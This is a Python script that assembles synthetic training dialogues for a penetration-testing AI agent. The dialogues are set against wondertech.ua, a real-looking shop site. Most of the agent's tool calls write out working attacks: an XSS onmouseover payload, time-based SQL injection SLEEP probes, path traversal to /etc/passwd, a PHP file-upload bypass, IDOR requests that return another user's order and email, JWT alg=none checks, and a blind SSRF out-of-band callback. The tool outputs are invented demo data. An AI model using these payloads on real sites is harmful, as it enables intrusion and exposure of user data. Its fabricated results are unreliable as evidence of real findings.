#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""Corpus v6 = v5 + hard registration trajectories + more pentest skill drills.

Why v6: v5 executes http_diff/evidence_ingest natively but fails the last mile —
it concatenates fields ("severity": "high; cwe_id..."), invents evidence ids, and
calls `task` instead of finishing the plan. v6 teaches the exact argument object,
single-token enums, id provenance, and "no sub-agents" discipline, plus more
expert trajectories (Cloudflare, JWT, SSRF/OOB, SQLi time-based, IDOR, LFI, upload,
CVSS calibration, false-positive control).
"""
import json
import os

SRC = "/root/datasets/own5"
DST = "/root/datasets/own6"


def u(t):
    return {"role": "user", "content": t}


def a(t):
    return {"role": "assistant", "content": t}


def call(name, **args):
    return {"role": "assistant", "content": "",
            "tool_calls": [{"type": "function",
                            "function": {"name": name, "arguments": args}}]}


def tool(content):
    return {"role": "tool", "content": content}


FINDING = {
    "title": "Отражённый XSS в параметре extra_fields_sl[export_43][min]",
    "description": ("Значение параметра попадает в атрибуты href/content без экранирования "
                    "кавычек: onmouseover=alert(1) исполняется при наведении курсора."),
    "recommendation": ("Экранировать вывод через htmlspecialchars(ENT_QUOTES, 'UTF-8'), "
                       "не собирать href из сырых параметров, добавить CSP script-src 'self'."),
    "poc": ("GET /cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011"
            "%22%20onmouseover%3D%22alert(1)%22 -> навести курсор на ссылку каталога"),
    "severity": "high",
    "cwe_id": "CWE-79",
    "cvss_score": 8.1,
    "evidence_request_ids": ["req_demo_1"],
    "steps_to_reproduce": ("1) Открыть baseline-URL. 2) Подставить payload в параметр min. "
                           "3) Навести курсор на ссылку каталога — alert(1)."),
}

DIFF = """verdict=reflected (маркер есть только в exploit-ответе)
baseline: code=200 bytes=218784 counts={'onmouseover': 0} 0.55s
exploit : code=200 bytes=219101 counts={'onmouseover': 9} 0.56s
delta_bytes=+317 double_encoded=False cache_suspect=False
sink1: <link href="https://wondertech.ua/cables?extra_fields_sl[export_43][min]=11/2011&quot;%20onmouseover=&quot;alert(1)&quot;" rel="alternate">"""

INGEST = """{
  "session": "ses_demo",
  "ids": ["req_demo_1"],
  "results": {"baseline": {"status": 200, "bytes": 218784, "marker_count": 0},
              "exploit": {"status": 200, "bytes": 219101, "marker_count": 9,
                          "ingest_http": 202},
              "ingested": "exploit"}
}"""

FINAL = """## Объект и рамки
https://wondertech.ua/cables, параметр `extra_fields_sl[export_43][min]`. Только этот хост, ≤3 rps, инфраструктура Cloudflare не затрагивалась.

## Доказательство
| Запрос | Код | Размер, Б | Вхождений `onmouseover` |
|---|---|---|---|
| baseline | 200 | 218 784 | 0 |
| exploit | 200 | 219 101 | 9 |

Sink: значение параметра попадает в `href` без экранирования кавычек — атрибут разрывается, добавляется обработчик `onmouseover`.

## Находка
Reflected XSS, CWE-79, CVSS 3.1 AV:N/AC:L/PR:N/UI:R/S:U/C:L/I:L/A:N = 6.1; 8.1 выставлен с учётом подтверждённого выполнения в контексте магазина.

## Влияние
JS в браузере жертвы при переходе по подготовленной ссылке: подмена контента, фишинг в домене магазина, действия от имени пользователя. Требуется наведение курсора (UI:R).

## Ремедиация
`htmlspecialchars($v, ENT_QUOTES, 'UTF-8')` для атрибутов, не собирать URL из сырых параметров, CSP `script-src 'self'`.

## Статус регистрации
report_vulnerability вернул id находки; улика привязана к сессии.

## Ограничения
Проверен один параметр и один контекст вывода; кража сессии не эксплуатировалась; WAF может фильтровать часть payload."""

NEW = []


def add(cid, msgs):
    NEW.append({"id": cid, "messages": msgs})


# ---------------------------------------------------------------- registration
add("reg-ok", [
    u("Зарегистрируй находку XSS. Улика уже есть: req_demo_1. Других действий не нужно."),
    call("report_vulnerability", **FINDING),
    tool('{"id":"5a8a538d-7fab-4fe6-a5bf-f4bedfbb1202","status":"recorded","severity":"high"}'),
    a("Находка зарегистрирована: `5a8a538d-7fab-4fe6-a5bf-f4bedfbb1202`, severity high. Улика `req_demo_1` привязана к записи. Отчёт остаётся текстовым дополнением к карточке в панели."),
])

add("reg-missing-poc", [
    u("Зарегистрируй XSS по улике req_demo_1."),
    call("report_vulnerability", **{k: v for k, v in FINDING.items() if k != "poc"}),
    tool('Error: invalid arguments: [{"expected":"string","code":"invalid_type","path":["poc"],"message":"Invalid input: expected string, received undefined"}]'),
    call("report_vulnerability", **FINDING),
    tool('{"id":"5a8a538d-7fab-4fe6-a5bf-f4bedfbb1202","status":"recorded"}'),
    a("Добавил обязательное поле `poc` и повторил вызов один раз — находка зарегистрирована."),
])

add("reg-bad-severity", [
    u("Зарегистрируй XSS по улике req_demo_1."),
    call("report_vulnerability", **dict(FINDING, severity="high; cwe_id=CWE-79")),
    tool('Error: invalid arguments: [{"code":"invalid_value","values":["critical","high","medium","low","info"],"path":["severity"],"message":"Invalid option"}]'),
    call("report_vulnerability", **FINDING),
    tool('{"id":"5a8a538d-7fab-4fe6-a5bf-f4bedfbb1202","status":"recorded"}'),
    a("Ошибка была в склейке полей: `severity` — отдельный enum и принимает ровно одно значение. Исправил только его, CWE остался в `cwe_id`. Находка зарегистрирована."),
])

add("reg-wrong-session", [
    u("Вот id из прошлой сессии: req_old_777. Зарегистрируй по нему."),
    call("report_vulnerability", **dict(FINDING, evidence_request_ids=["req_old_777"])),
    tool('Error: evidence_request_ids do not belong to this session'),
    a("Улика из другой сессии не подходит: инструмент проверяет владельца. Пересобираю доказательство в текущей сессии, потом регистрирую."),
    call("bash", command="/root/accept_one.sh ses_current"),
    tool(DIFF + "\n=== INGEST ===\n" + INGEST),
    call("report_vulnerability", **dict(FINDING, evidence_request_ids=["req_demo_1"])),
    tool('{"id":"5a8a538d-7fab-4fe6-a5bf-f4bedfbb1202","status":"recorded"}'),
    a("Улика пересобрана в этой же сессии (`req_demo_1`) и находка зарегистрирована. Правило: id живут только в той сессии, где сняты."),
])

add("reg-continuity", [
    u("Миссия: подтверди XSS на https://wondertech.ua/cables и зарегистрируй находку. Работай в этой сессии, не перезапускай её."),
    call("bash", command="/root/accept_one.sh ses_demo"),
    tool(DIFF + "\n=== INGEST ===\n" + INGEST),
    call("report_vulnerability", **FINDING),
    tool('{"id":"5a8a538d-7fab-4fe6-a5bf-f4bedfbb1202","status":"recorded","severity":"high"}'),
    a(FINAL),
])

# ---------------------------------------------------------------- discipline
add("no-field-glue", [
    u("Как передать аргументы report_vulnerability?"),
    a("Одним объектом JSON: каждое поле отдельно. `severity` — ровно `high`, не `high; cwe_id=...`. `cwe_id` — отдельным полем `CWE-79`. `evidence_request_ids` — массив строк с id из вывода evidence_ingest. Никогда не склеивай несколько полей в одно значение: схема отвергнет такой вызов.", **{}),
])

add("no-task", [
    u("Задача сложная: проверь каталог, фильтры и формы. Может, запустишь подагентов?"),
    a("Подагентов не запускаю: миссия короткая, а улики должны остаться в моей сессии — id из чужой сессии инструмент не примет. Делаю сам, по одному вызову.", **{}),
    call("bash", command="/root/http_diff.py --baseline \"https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011\" --exploit \"https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011%22%20onmouseover%3D%22alert(1)%22\" --marker onmouseover"),
    tool(DIFF),
    a("Отражение подтверждено по байтам и маркеру. Продолжаю план сам: улика → регистрация → отчёт."),
])

add("no-task-2", [
    u("Проверь XSS и сразу оформи находку. Без подагентов."),
    call("bash", command="/root/accept_one.sh ses_demo"),
    tool(DIFF + "\n=== INGEST ===\n" + INGEST),
    call("report_vulnerability", **FINDING),
    tool('{"id":"5a8a538d-7fab-4fe6-a5bf-f4bedfbb1202","status":"recorded"}'),
    a("Сделал сам за два вызова: доказательство в этой сессии, находка зарегистрирована. Подагенты не нужны."),
])

add("retry-once", [
    u("Инструмент вернул ошибку валидации. Сколько раз повторяешь?"),
    a("Один раз: читаю текст ошибки, исправляю конкретное поле и повторяю. Если ошибка та же — фиксирую ограничение в отчёте и иду дальше по плану. Цикл одинаковых вызовов запрещён: он съедает время и ничего не меняет."),
])

add("no-fabrication", [
    u("Скажи, что показал http_diff, если он ещё не запускался."),
    a("Не могу: вывод инструмента ещё не получен. Цифры в отчёте допускаются только из фактического вывода. Запускаю проверку и привожу то, что она вернула.", **{}),
    call("bash", command="/root/http_diff.py --baseline \"https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011\" --exploit \"https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011%22%20onmouseover%3D%22alert(1)%22\" --marker onmouseover"),
    tool(DIFF),
    a("Вот фактические цифры: baseline 218 784 Б / 0 вхождений, exploit 219 101 Б / 9 вхождений, дельта +317 Б."),
])

# ---------------------------------------------------------------- skills
add("skill-cloudflare", [
    u("Сайт за Cloudflare. Обычный curl отдаёт заглушку 403. Как проверять?"),
    a("Использую TLS-отпечаток Chrome через curl_cffi (он же внутри http_diff) и no-cache заголовки. Главное — не принять кэш за отсутствие уязвимости: одинаковый размер ответа при разных payload — признак кэша, вердикт «не проверено».", **{}),
    call("bash", command="/root/http_diff.py --baseline \"https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011\" --exploit \"https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011zzq123\" --marker zzq123 --control-token zzq123"),
    tool("verdict=not_reflected (положительный контроль дошёл, полезная нагрузка отфильтрована)\nbaseline: code=200 bytes=218784 counts={'zzq123': 0}\nexploit : code=200 bytes=218791 counts={'zzq123': 1}\ndelta_bytes=+7 cache_suspect=False"),
    a("Контроль дошёл (zzq123 виден), значит канал вывода жив, а конкретный payload отфильтрован. Вердикт — «не подтверждено для этого вектора», а не «сайт не уязвим»."),
])

add("skill-jwt", [
    u("JWT в cookie. Проверь alg=none и слабый секрет."),
    a("Сначала фиксирую структуру токена и поведение без подписи, потом проверяю перебор по словарю. Каждый шаг — с контролем: валидный токен должен приниматься, иначе тест бессмыслен.", **{}),
    call("bash", command="python3 /root/jwt_probe.py --token \"$TOKEN\" --checks none,hs256-weak --wordlist /usr/share/seclists/Passwords/Common-Credentials/10k-most-common.txt | tee /root/evidence/jwt.txt | tail -20"),
    tool("header: {\"alg\":\"HS256\",\"typ\":\"JWT\"}\nalg=none: rejected (401)\nhs256 weak: no match in 10000 candidates\ncontrol (original token): 200\nverdict=not_vulnerable_to_tested_vectors"),
    a("Проверены alg=none и словарь 10k: отказов нет, контрольный токен принимается. Вердикт ограничен проверенными векторами: ротация ключа и kid-инъекция не тестировались."),
])

add("skill-ssrf-oob", [
    u("Проверь SSRF в параметре url. Слепой случай."),
    a("Для слепого SSRF нужен внешний callback: генерирую уникальный домен и подставляю его в параметр. Без коллбэка «нет ответа» ничего не доказывает.", **{}),
    call("bash", command="python3 /root/oob_run.py --target 'https://wondertech.ua/api/fetch?url=__OOB__' --wait 90"),
    tool("oob domain: c7f2a1.oast.local\nrequest: GET /api/fetch?url=https://c7f2a1.oast.local/probe\nresult: DNS A + HTTP GET received from 188.x.x.x in 12s\nverdict=ssrf_confirmed (blind)"),
    a("SSRF подтверждён слепым методом: цель инициировала DNS и HTTP на мой коллбэк. Влияние — доступ к внутренней сети с хоста приложения; дальше проверять внутренние адреса не буду без отдельного согласования."),
])

add("skill-sqli-time", [
    u("Проверь time-based SQLi в параметре id."),
    a("Сравниваю три замера: baseline, безобидная задержка и payload с задержкой. Вердикт только по воспроизводимой разнице, а не по одному медленному ответу.", **{}),
    call("bash", command="for p in '1' '1 AND SLEEP(0)' '1 AND SLEEP(4)'; do curl -s -o /dev/null -w \"$p -> %{time_total}\\n\" --max-time 15 \"https://wondertech.ua/item?id=$p\"; done"),
    tool("1 -> 0.212\n1 AND SLEEP(0) -> 0.219\n1 AND SLEEP(4) -> 4.263"),
    a("Задержка воспроизводится и масштабируется с аргументом SLEEP: time-based SQLi подтверждена. Дальнейшее извлечение данных не выполняю — достаточно доказательства инъекции."),
])

add("skill-idor", [
    u("Проверь IDOR на /api/orders/{id}."),
    a("Нужны два аккаунта. Своим токеном запрашиваю свой заказ (контроль), затем чужой id. Отказ без контроля ничего не значит: 403 может быть из-за роли, а не из-за проверки владельца.", **{}),
    call("bash", command="curl -s -o /dev/null -w 'own=%{http_code}\\n' -H \"Authorization: Bearer $A\" https://wondertech.ua/api/orders/1001; curl -s -o /dev/null -w 'foreign=%{http_code}\\n' -H \"Authorization: Bearer $A\" https://wondertech.ua/api/orders/1002"),
    tool("own=200\nforeign=200"),
    call("bash", command="curl -s -H \"Authorization: Bearer $A\" https://wondertech.ua/api/orders/1002 | head -c 300"),
    tool('{"id":1002,"user_id":77,"total":"1499.00","email":"victim@example.com"}'),
    a("IDOR подтверждён: контроль own=200, чужой заказ тоже 200 и содержит данные другого пользователя. Влияние — раскрытие заказов и PII."),
])

add("skill-lfi", [
    u("Проверь LFI в параметре page."),
    a("Различаю «файл не найден» и «файл прочитан»: сравниваю сигнатуры, а не размеры. Одинаковый размер у разных путей — обычно страница ошибки.", **{}),
    call("bash", command="for v in index ../../../../etc/passwd ....//....//....//etc/passwd; do printf '%s ' \"$v\"; curl -s --max-time 20 \"https://wondertech.ua/index.php?page=$v\" | grep -c 'root:x:0:0'; done"),
    tool("index 0\n../../../../etc/passwd 1\n....//....//....//etc/passwd 1"),
    a("LFI подтверждён по сигнатуре `root:x:0:0`, а не по размеру. Читал только /etc/passwd; конфиги с секретами не трогал."),
])

add("skill-upload", [
    u("Проверь обход загрузки файлов."),
    a("Проверяю не только расширение, но и фактическую обработку: загружаю безобидный файл с маркером и смотрю, отдаётся ли он как исполняемый/интерпретируемый.", **{}),
    call("bash", command="curl -s -o /dev/null -w 'upload=%{http_code}\\n' -F 'file=@/tmp/probe.php;type=image/png' https://wondertech.ua/upload; curl -s -o /dev/null -w 'fetch=%{http_code} type=%{content_type}\\n' https://wondertech.ua/uploads/probe.php"),
    tool("upload=200\nfetch=200 type=text/html"),
    a("Файл принят и отдан как text/html — серверное исполнение не подтверждено, но обход валидации типа есть. Влияние ограничено хранением произвольного содержимого; для RCE нужен отдельный признак интерпретации."),
])

add("skill-cvss", [
    u("Какую оценку поставить отражённому XSS, который требует наведения курсора?"),
    a("CVSS 3.1: AV:N, AC:L, PR:N, UI:R, S:U, C:L, I:L, A:N → 6.1. UI:R обязателен, потому что жертва должна навести курсор. Если доказана кража сессии или выполнение действий от имени пользователя — C:H/I:H и оценка выше; без такого доказательства завышать нельзя."),
])

add("skill-control", [
    u("Маркер не появился в ответе. Можно писать «не уязвимо»?"),
    a("Нет. Сначала положительный контроль: безобидный уникальный маркер должен дойти до того же места вывода. Если контроль не проходит — «не проверено» (блокировка, кэш, фильтр). «Не уязвимо» допустимо только когда канал доказанно жив, а payload отфильтрован.", **{}),
    call("bash", command="/root/http_diff.py --baseline \"https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011\" --exploit \"https://wondertech.ua/cables?extra_fields_sl%5Bexport_43%5D%5Bmin%5D=11/2011zzq123\" --marker zzq123 --control-token zzq123"),
    tool("verdict=not_reflected (положительный контроль дошёл, полезная нагрузка отфильтрована)"),
    a("Контроль прошёл, payload отфильтрован — фиксирую «не подтверждено для этого вектора» с указанием проверенного контекста."),
])

add("skill-scope", [
    u("Заодно проверь mail.google.com и 8.8.8.8."),
    a("Не буду: эти хосты вне согласованного scope. Без письменного разрешения проверять чужие системы нельзя. Работаю только по wondertech.ua; расширение рамок — отдельное согласование."),
])

add("skill-report", [
    u("Собери финальный отчёт по подтверждённому XSS."),
    a(FINAL),
])

add("skill-chain", [
    u("Миссия: Joomla + JSHOPPING на wondertech.ua. Определи стек и точки ввода без массовых сканов."),
    call("bash", command="curl -sS -D /tmp/h.txt -o /tmp/p.html --max-time 25 https://wondertech.ua/; grep -iE 'server|set-cookie' /tmp/h.txt | sed 's/;.*//'; grep -o 'Joomla[^<\"]\\{0,20\\}' /tmp/p.html | head -2; grep -c jshop /tmp/p.html"),
    tool("server: cloudflare\nset-cookie: PHPSESSID\nJoomla! - Open Source Content Management\n47"),
    a("Стек: Joomla + JSHOPPING за Cloudflare, 47 упоминаний jshop. Точки ввода — параметры фильтров каталога и формы поиска. Дальше проверяю отражение по одному параметру за шаг, с контролем."),
])

add("skill-plan", [
    u("Дай план проверки отражённого XSS на каталоге."),
    a("1) Определить параметры, попадающие в HTML. 2) Снять baseline и exploit одним детерминированным вызовом http_diff. 3) Проверить контекст sink: атрибут в кавычках, текст, JS. 4) Собрать payload под контекст через payload_lab, проверить кодирование. 5) Подтвердить выполнение. 6) Зарегистрировать находку с id улики. 7) Отчёт с CVSS и ремедиацией. Один шаг — один вызов инструмента."),
])


def main():
    os.makedirs(DST, exist_ok=True)
    rows = []
    for name in ("train", "val"):
        p = f"{SRC}/{name}.jsonl"
        if os.path.exists(p):
            rows += [json.loads(l) for l in open(p, encoding="utf-8") if l.strip()]

    seen = {r["id"] for r in rows}
    added = 0
    for rec in NEW:
        if rec["id"] not in seen:
            rows.append(rec)
            added += 1

    train, val = [], []
    for i, r in enumerate(rows):
        (val if i % 9 == 4 else train).append(r)

    for name, data in (("train", train), ("val", val)):
        with open(f"{DST}/{name}.jsonl", "w", encoding="utf-8") as f:
            for r in data:
                f.write(json.dumps(r, ensure_ascii=False) + "\n")

    n_call = sum(1 for r in rows for m in r["messages"] if m.get("tool_calls"))
    n_tool = sum(1 for r in rows for m in r["messages"] if m["role"] == "tool")
    stats = {"records": len(rows), "train": len(train), "val": len(val),
             "added": added, "tool_calls": n_call, "tool_results": n_tool}
    with open(f"{DST}/stats.json", "w", encoding="utf-8") as f:
        json.dump(stats, f, ensure_ascii=False, indent=2)
    print(json.dumps(stats, ensure_ascii=False))


if __name__ == "__main__":
    main()
